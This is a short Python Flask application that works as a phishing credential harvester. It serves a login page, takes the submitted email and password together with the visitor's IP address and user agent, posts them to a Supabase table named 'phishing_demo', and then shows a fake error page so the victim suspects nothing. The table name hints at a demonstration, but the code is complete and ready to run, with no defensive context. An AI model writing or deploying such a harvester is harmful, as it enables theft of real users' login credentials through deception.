from flask import Flask, request, render_template_string, redirect, url_for
import os
import requests
from dotenv import load_dotenv

# Load environment variables
load_dotenv()

app = Flask(__name__)

# Supabase configuration
SUPABASE_URL = os.getenv('SUPABASE_URL')
SUPABASE_KEY = os.getenv('SUPABASE_KEY')

@app.route('/')
def index():
    # Serve the original index.html
    with open('index.html', 'r') as f:
        return f.read()

@app.route('/login', methods=['POST'])
def login():
    # Get form data
    email = request.form.get('email', '')
    password = request.form.get('password', '')
    
    # Get client info
    ip = request.remote_addr
    user_agent = request.headers.get('User-Agent', '')
    
    # Prepare payload for Supabase
    payload = {
        'ip': ip,
        'email': email,
        'password': password,
        'user_agent': user_agent
    }
    
    # Send data to Supabase
    headers = {
        'Content-Type': 'application/json',
        'apikey': SUPABASE_KEY,
        'Authorization': f'Bearer {SUPABASE_KEY}',
        'Prefer': 'return=minimal'
    }
    
    try:
        response = requests.post(
            f"{SUPABASE_URL}/rest/v1/phishing_demo",
            json=payload,
            headers=headers
        )
        response.raise_for_status()
    except requests.exceptions.RequestException as e:
        print(f"Error sending data to Supabase: {e}")
    
    # Return error page (same behavior as PHP)
    error_page = """
    <!DOCTYPE html>
    <html>
    <head>
        <title>Error</title>
        <style>body{font-family:Roboto,arial,sans-serif;text-align:center;margin-top:10%}</style>
    </head>
    <body>
        <h2>Something went wrong</h2>
        <p>Please try again later.</p>
    </body>
    </html>
    """
    return error_page, 400

if __name__ == '__main__':
    app.run(debug=True, port=5000)
